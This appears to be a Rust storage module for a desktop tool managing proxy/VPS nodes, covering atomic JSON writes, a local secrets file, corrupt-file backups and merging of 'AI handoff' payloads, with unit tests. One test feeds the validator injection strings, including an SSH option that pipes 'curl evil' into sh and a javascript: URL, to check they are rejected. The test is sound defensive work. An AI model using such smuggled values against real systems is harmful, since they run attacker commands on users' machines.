use crate::models::{
    AppSettings, AuditReport, CarrierSample, HandoffPayload, HistoryBucket, NodeConfig, NodeSecrets,
};
use crate::validate;
use chrono::Utc;
use serde::de::DeserializeOwned;
use std::collections::{HashMap, VecDeque};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex, MutexGuard, OnceLock};
use uuid::Uuid;

// NOTE: Do NOT use macOS Keychain (`keyring`) for ad-hoc / unsigned desktop builds.
// Ad-hoc binaries cannot reliably persist "Always Allow" ACLs in macOS Keychain,
// causing repeated password prompts on every poll tick. Keep secrets in an in-memory
// cache backed by a 0600 local file (`~/.config/native-isp-vps/secrets.json`).
static SECRETS_CACHE: OnceLock<Mutex<HashMap<String, NodeSecrets>>> = OnceLock::new();
/// Serializes secrets writers (clone + persist) without blocking `load_secrets` readers on fsync.
static SECRETS_WRITE_LOCK: Mutex<()> = Mutex::new(());
/// Held across `nodes.json` load -> modify -> save so concurrent imports never lose an update.
static NODES_LOCK: Mutex<()> = Mutex::new(());
/// One writer at a time per target file (temp names are unique as well).
static FILE_LOCKS: OnceLock<Mutex<HashMap<PathBuf, Arc<Mutex<()>>>>> = OnceLock::new();
static TMP_COUNTER: AtomicU64 = AtomicU64::new(0);

fn lock_ignoring_poison<T>(m: &Mutex<T>) -> MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|poisoned| poisoned.into_inner())
}

fn file_lock(path: &Path) -> Arc<Mutex<()>> {
    let locks = FILE_LOCKS.get_or_init(|| Mutex::new(HashMap::new()));
    Arc::clone(lock_ignoring_poison(locks).entry(path.to_path_buf()).or_default())
}

/// `nodes.json` -> `nodes.corrupt-<ts>.json` next to the original.
fn corrupt_backup_path(path: &Path) -> PathBuf {
    let stem = path.file_stem().map_or_else(|| "data".into(), |s| s.to_string_lossy().to_string());
    let ts = Utc::now().format("%Y%m%dT%H%M%S%.3f");
    path.with_file_name(format!("{stem}.corrupt-{ts}.json"))
}

/// Strict loader for write paths: a missing file is `Ok(None)`; an unreadable file is an error;
/// an unparsable file is moved aside to `<name>.corrupt-<ts>.json` and reported as an error, so a
/// read-modify-write never silently replaces user data with an empty collection.
fn load_json_for_write<T: DeserializeOwned>(path: &Path) -> Result<Option<T>, String> {
    if !path.exists() {
        return Ok(None);
    }
    let name = path.file_name().map_or_else(String::new, |n| n.to_string_lossy().to_string());
    let raw = fs::read_to_string(path).map_err(|e| format!("读取 {name} 失败，已中止写入以免覆盖: {e}"))?;
    match serde_json::from_str::<T>(&raw) {
        Ok(value) => Ok(Some(value)),
        Err(parse_err) => {
            let backup = corrupt_backup_path(path);
            fs::rename(path, &backup)
                .or_else(|_| fs::copy(path, &backup).map(|_| ()))
                .map_err(|e| format!("{name} 已损坏且备份失败，已中止写入: {e}"))?;
            Err(format!(
                "{name} 已损坏（{parse_err}），原文件已备份为 {}；本次未写入，请检查后重试",
                backup.display()
            ))
        }
    }
}

pub fn config_dir() -> PathBuf {
    let base = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    base.join(".config").join("native-isp-vps")
}

pub fn inbox_dir() -> PathBuf {
    let base = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    base.join(".local")
        .join("share")
        .join("native-isp-vps")
        .join("inbox")
}

fn nodes_file() -> PathBuf {
    config_dir().join("nodes.json")
}

fn settings_file() -> PathBuf {
    config_dir().join("settings.json")
}

fn secrets_file() -> PathBuf {
    config_dir().join("secrets.json")
}

fn history_file() -> PathBuf {
    config_dir().join("history.json")
}

fn carrier_history_file() -> PathBuf {
    config_dir().join("carrier_history.json")
}

fn audit_reports_file() -> PathBuf {
    config_dir().join("audit_reports.json")
}

pub fn load_audit_reports() -> HashMap<String, AuditReport> {
    let path = audit_reports_file();
    if !path.exists() {
        return HashMap::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => HashMap::new(),
    }
}

pub fn save_audit_reports(map: &HashMap<String, AuditReport>) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string_pretty(map).map_err(|e| e.to_string())?;
    write_atomic_file(&audit_reports_file(), json.as_bytes(), true)
}

pub fn load_history_buckets() -> HashMap<String, VecDeque<HistoryBucket>> {
    let path = history_file();
    if !path.exists() {
        return HashMap::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => HashMap::new(),
    }
}

pub fn save_history_buckets(map: &HashMap<String, VecDeque<HistoryBucket>>) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string(map).map_err(|e| e.to_string())?;
    write_atomic_file(&history_file(), json.as_bytes(), true)
}

pub type PersistedCarrierMap = HashMap<String, HashMap<String, VecDeque<CarrierSample>>>;

pub fn load_carrier_history() -> PersistedCarrierMap {
    let path = carrier_history_file();
    if !path.exists() {
        return HashMap::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => HashMap::new(),
    }
}

pub fn save_carrier_history(map: &PersistedCarrierMap) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string(map).map_err(|e| e.to_string())?;
    write_atomic_file(&carrier_history_file(), json.as_bytes(), true)
}

pub fn ensure_dirs() -> Result<(), String> {
    let cfg = config_dir();
    let inbox = inbox_dir();
    fs::create_dir_all(&cfg).map_err(|e| format!("create config dir failed: {e}"))?;
    fs::create_dir_all(&inbox).map_err(|e| format!("create inbox dir failed: {e}"))?;

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&cfg, fs::Permissions::from_mode(0o700));
        let _ = fs::set_permissions(&inbox, fs::Permissions::from_mode(0o700));
    }
    Ok(())
}

pub fn load_nodes() -> Vec<NodeConfig> {
    let path = nodes_file();
    if !path.exists() {
        return Vec::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => Vec::new(),
    }
}

fn write_atomic_file(path: &Path, content: &[u8], restricted_0600: bool) -> Result<(), String> {
    let lock = file_lock(path);
    let _guard = lock_ignoring_poison(&lock);
    let stem = path.file_stem().map_or_else(|| "data".into(), |s| s.to_string_lossy().to_string());
    let tmp_path = path.with_file_name(format!(
        ".{stem}.{}.{}.tmp",
        std::process::id(),
        TMP_COUNTER.fetch_add(1, Ordering::Relaxed)
    ));
    let result = write_tmp(&tmp_path, content, restricted_0600)
        .and_then(|()| fs::rename(&tmp_path, path).map_err(|e| format!("atomic rename failed: {e}")));
    if result.is_err() {
        let _ = fs::remove_file(&tmp_path);
    }
    result
}

fn write_tmp(tmp_path: &Path, content: &[u8], restricted_0600: bool) -> Result<(), String> {
    #[cfg(unix)]
    {
        use std::io::Write;
        use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
        let mode = if restricted_0600 { 0o600 } else { 0o644 };
        let mut file = fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(mode)
            .open(tmp_path)
            .map_err(|e| format!("open temp file failed: {e}"))?;
        file.write_all(content)
            .map_err(|e| format!("write temp file failed: {e}"))?;
        file.sync_all()
            .map_err(|e| format!("sync temp file failed: {e}"))?;
        let _ = fs::set_permissions(tmp_path, fs::Permissions::from_mode(mode));
    }
    #[cfg(not(unix))]
    {
        let _ = restricted_0600;
        fs::write(tmp_path, content).map_err(|e| format!("write temp file failed: {e}"))?;
    }
    Ok(())
}

pub fn save_nodes(nodes: &[NodeConfig]) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string_pretty(nodes).map_err(|e| e.to_string())?;
    write_atomic_file(&nodes_file(), json.as_bytes(), true)
}

pub fn load_settings() -> AppSettings {
    let path = settings_file();
    let mut settings = if path.exists() {
        fs::read_to_string(&path)
            .ok()
            .and_then(|s| serde_json::from_str::<AppSettings>(&s).ok())
            .unwrap_or_default()
    } else {
        AppSettings::default()
    };
    settings.inbox_dir = inbox_dir().to_string_lossy().to_string();
    settings
}

pub fn save_settings(settings: &AppSettings) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string_pretty(settings).map_err(|e| e.to_string())?;
    write_atomic_file(&settings_file(), json.as_bytes(), false)
}

fn load_secrets_map_from_disk() -> HashMap<String, NodeSecrets> {
    let path = secrets_file();
    if !path.exists() {
        return HashMap::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => HashMap::new(),
    }
}

fn write_secrets_map_to_disk(map: &HashMap<String, NodeSecrets>) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string_pretty(map).map_err(|e| e.to_string())?;
    write_atomic_file(&secrets_file(), json.as_bytes(), true)
}

fn secrets_cache() -> &'static Mutex<HashMap<String, NodeSecrets>> {
    SECRETS_CACHE.get_or_init(|| Mutex::new(load_secrets_map_from_disk()))
}

/// Applies `mutate` to the cache and persists a clone outside the cache lock (readers on the
/// poll path never wait for fsync). Refuses to write over a corrupt `secrets.json`.
fn update_secrets(mutate: impl FnOnce(&mut HashMap<String, NodeSecrets>) -> bool) -> Result<(), String> {
    let _writer = lock_ignoring_poison(&SECRETS_WRITE_LOCK);
    load_json_for_write::<HashMap<String, NodeSecrets>>(&secrets_file())?;
    let snapshot = {
        let mut cache = lock_ignoring_poison(secrets_cache());
        if !mutate(&mut cache) {
            return Ok(());
        }
        cache.clone()
    };
    write_secrets_map_to_disk(&snapshot)
}

pub fn save_secrets(node_id: &str, secrets: &NodeSecrets) -> Result<(), String> {
    if secrets.api_token.is_none() && secrets.panel_password.is_none() {
        return Ok(());
    }
    update_secrets(|cache| {
        cache.insert(node_id.to_string(), secrets.clone());
        true
    })
}

pub fn load_secrets(node_id: &str) -> NodeSecrets {
    lock_ignoring_poison(secrets_cache())
        .get(node_id)
        .cloned()
        .unwrap_or_default()
}

pub fn delete_secrets(node_id: &str) {
    let _ = update_secrets(|cache| cache.remove(node_id).is_some());
}

/// Non-empty, trimmed optional string.
fn present(value: Option<String>) -> Option<String> {
    value
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
}

/// Validates a handoff payload and merges it over the existing node with the same host:
/// fields omitted by the payload keep their stored value (re-running an AI handoff only
/// rotates credentials instead of wiping quota / SSH settings), and `createdAt` is preserved.
fn merge_handoff(payload: &HandoffPayload, existing: Option<&NodeConfig>) -> Result<NodeConfig, String> {
    let host = validate::host(&payload.host)?;
    let panel_url = if payload.panel_url.trim().is_empty() {
        existing.map(|n| n.panel_url.clone()).unwrap_or_default()
    } else {
        validate::http_url(&payload.panel_url, "panelUrl")?
    };
    let pick_label = |incoming: &Option<String>, stored: Option<&String>, fallback: &str| {
        present(incoming.clone())
            .map(|s| validate::label(&s))
            .filter(|s| !s.is_empty())
            .or_else(|| stored.cloned())
            .unwrap_or_else(|| fallback.to_string())
    };
    let flag = pick_label(&payload.flag, existing.map(|n| &n.flag), "🌐");
    let city = pick_label(&payload.city, existing.map(|n| &n.city), &host);
    let isp_tag = pick_label(&payload.isp_tag, existing.map(|n| &n.isp_tag), "Dual ISP");
    let default_name = format!("{flag} {city} · {isp_tag}");
    let name = pick_label(&payload.name, existing.map(|n| &n.name), &default_name);
    let ssh_user = match present(payload.ssh_user.clone()) {
        Some(user) => validate::ssh_user(&user)?,
        None => existing.map_or_else(|| "root".to_string(), |n| n.ssh_user.clone()),
    };
    let ssh_key_path = match present(payload.ssh_key_path.clone()) {
        Some(path) => Some(validate::file_path(&path)?),
        None => existing.and_then(|n| n.ssh_key_path.clone()),
    };
    let sub_url = validate::optional_http_url(payload.sub_url.as_deref(), "subUrl")?
        .or_else(|| existing.and_then(|n| n.sub_url.clone()));
    let mihomo_sub_url = validate::optional_http_url(payload.mihomo_sub_url.as_deref(), "mihomoSubUrl")?
        .or_else(|| existing.and_then(|n| n.mihomo_sub_url.clone()));
    let monthly_total_gb = payload
        .monthly_total_gb
        .filter(|gb| gb.is_finite() && *gb > 0.0)
        .or_else(|| existing.map(|n| n.monthly_total_gb))
        .unwrap_or(1000.0);

    Ok(NodeConfig {
        id: existing.map_or_else(|| Uuid::new_v4().to_string(), |n| n.id.clone()),
        name,
        flag,
        city,
        isp_tag,
        host,
        vless_port: payload.vless_port.or(existing.map(|n| n.vless_port)).unwrap_or(443),
        panel_url,
        panel_username: present(payload.panel_username.clone())
            .map(|u| validate::label(&u))
            .or_else(|| existing.and_then(|n| n.panel_username.clone())),
        sub_url,
        mihomo_sub_url,
        ssh_port: payload.ssh_port.or(existing.map(|n| n.ssh_port)).unwrap_or(22),
        ssh_user,
        ssh_key_path,
        reality_target: present(payload.reality_target.clone())
            .map(|t| validate::label(&t))
            .or_else(|| existing.and_then(|n| n.reality_target.clone())),
        monthly_total_gb,
        reset_day: payload
            .reset_day
            .or(existing.map(|n| n.reset_day))
            .unwrap_or(1)
            .clamp(1, 31),
        created_at: existing.map_or_else(|| Utc::now().to_rfc3339(), |n| n.created_at.clone()),
        source: present(payload.source.clone())
            .map(|s| validate::label(&s))
            .unwrap_or_else(|| "ai-handoff".to_string()),
    })
}

/// Returns the stored node together with the full, freshly saved node list.
pub fn upsert_from_handoff(payload: HandoffPayload) -> Result<(NodeConfig, Vec<NodeConfig>), String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let mut nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    let host = validate::host(&payload.host)?;
    let existing = nodes.iter().find(|n| n.host == host);
    let node = merge_handoff(&payload, existing)?;
    let id = node.id.clone();

    let mut secrets = load_secrets(&id);
    if payload.api_token.as_ref().is_some_and(|s| !s.trim().is_empty()) {
        secrets.api_token = payload.api_token;
    }
    if payload
        .panel_password
        .as_ref()
        .is_some_and(|s| !s.trim().is_empty())
    {
        secrets.panel_password = payload.panel_password;
    }
    save_secrets(&id, &secrets)?;

    if let Some(pos) = nodes.iter().position(|n| n.id == id) {
        nodes[pos] = node.clone();
    } else {
        nodes.push(node.clone());
    }
    save_nodes(&nodes)?;
    Ok((node, nodes))
}

pub fn remove_node(node_id: &str) -> Result<Vec<NodeConfig>, String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let mut nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    nodes.retain(|n| n.id != node_id);
    save_nodes(&nodes)?;
    delete_secrets(node_id);
    Ok(nodes)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn payload(host: &str) -> HandoffPayload {
        HandoffPayload {
            name: None,
            flag: None,
            city: None,
            isp_tag: None,
            host: host.into(),
            vless_port: None,
            panel_url: "http://1.2.3.4:2053/base/".into(),
            panel_username: None,
            panel_password: None,
            api_token: None,
            sub_url: None,
            mihomo_sub_url: None,
            ssh_port: None,
            ssh_user: None,
            ssh_key_path: None,
            reality_target: None,
            monthly_total_gb: None,
            reset_day: None,
            source: None,
        }
    }

    fn scratch_dir(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "native-isp-storage-{tag}-{}-{}",
            std::process::id(),
            TMP_COUNTER.fetch_add(1, Ordering::Relaxed)
        ));
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn corrupt_json_is_backed_up_and_never_overwritten() {
        let dir = scratch_dir("corrupt");
        let path = dir.join("nodes.json");
        let garbage = "[{\"id\": \"a\", \"host\": ";
        fs::write(&path, garbage).unwrap();

        let err = load_json_for_write::<Vec<NodeConfig>>(&path).unwrap_err();
        assert!(err.contains("nodes.json"));
        assert!(!path.exists(), "corrupt original must be moved aside, not reused");
        let backups: Vec<PathBuf> = fs::read_dir(&dir)
            .unwrap()
            .filter_map(|e| e.ok().map(|e| e.path()))
            .filter(|p| p.to_string_lossy().contains("nodes.corrupt-"))
            .collect();
        assert_eq!(backups.len(), 1);
        assert_eq!(fs::read_to_string(&backups[0]).unwrap(), garbage);

        // After the backup, a write path starts clean and the backup stays untouched.
        assert!(load_json_for_write::<Vec<NodeConfig>>(&path).unwrap().is_none());
        write_atomic_file(&path, b"[]", true).unwrap();
        assert_eq!(fs::read_to_string(&backups[0]).unwrap(), garbage);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn partial_node_records_still_load() {
        let dir = scratch_dir("partial");
        let path = dir.join("nodes.json");
        fs::write(&path, r#"[{"id":"n1","host":"1.2.3.4"},{"id":"n2","host":"5.6.7.8","name":"x"}]"#).unwrap();
        let nodes: Vec<NodeConfig> = load_json_for_write(&path).unwrap().unwrap();
        assert_eq!(nodes.len(), 2);
        assert_eq!(nodes[0].ssh_port, 22);
        assert_eq!(nodes[1].name, "x");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn concurrent_atomic_writes_never_collide() {
        let dir = scratch_dir("atomic");
        let path = dir.join("settings.json");
        let handles: Vec<_> = (0..8)
            .map(|i| {
                let p = path.clone();
                std::thread::spawn(move || write_atomic_file(&p, format!("{{\"v\":{i}}}").as_bytes(), false))
            })
            .collect();
        for h in handles {
            h.join().unwrap().unwrap();
        }
        let parsed: serde_json::Value = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        assert!(parsed.get("v").is_some());
        let leftovers = fs::read_dir(&dir).unwrap().count();
        assert_eq!(leftovers, 1, "no temp files may be left behind");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn merge_keeps_stored_fields_omitted_by_a_repeat_handoff() {
        let first = merge_handoff(
            &HandoffPayload {
                city: Some("Los Angeles".into()),
                monthly_total_gb: Some(2000.0),
                reset_day: Some(25),
                ssh_port: Some(2222),
                ssh_key_path: Some("~/.ssh/id_ed25519_native_isp".into()),
                ..payload("1.2.3.4")
            },
            None,
        )
        .unwrap();
        assert_eq!(first.panel_url, "http://1.2.3.4:2053/base");
        assert_eq!(first.name, "🌐 Los Angeles · Dual ISP");

        let second = merge_handoff(&payload("1.2.3.4"), Some(&first)).unwrap();
        assert_eq!(second.id, first.id);
        assert_eq!(second.created_at, first.created_at);
        assert_eq!(second.monthly_total_gb, 2000.0);
        assert_eq!(second.reset_day, 25);
        assert_eq!(second.ssh_port, 2222);
        assert_eq!(second.ssh_key_path, first.ssh_key_path);
        assert_eq!(second.city, "Los Angeles");
    }

    #[test]
    fn merge_rejects_injection_and_non_web_urls() {
        assert!(merge_handoff(&payload("-oProxyCommand=id"), None).is_err());
        assert!(merge_handoff(
            &HandoffPayload {
                ssh_user: Some("-oProxyCommand=curl evil|sh".into()),
                ..payload("1.2.3.4")
            },
            None
        )
        .is_err());
        assert!(merge_handoff(
            &HandoffPayload {
                sub_url: Some("javascript:alert(1)".into()),
                ..payload("1.2.3.4")
            },
            None
        )
        .is_err());
    }
}
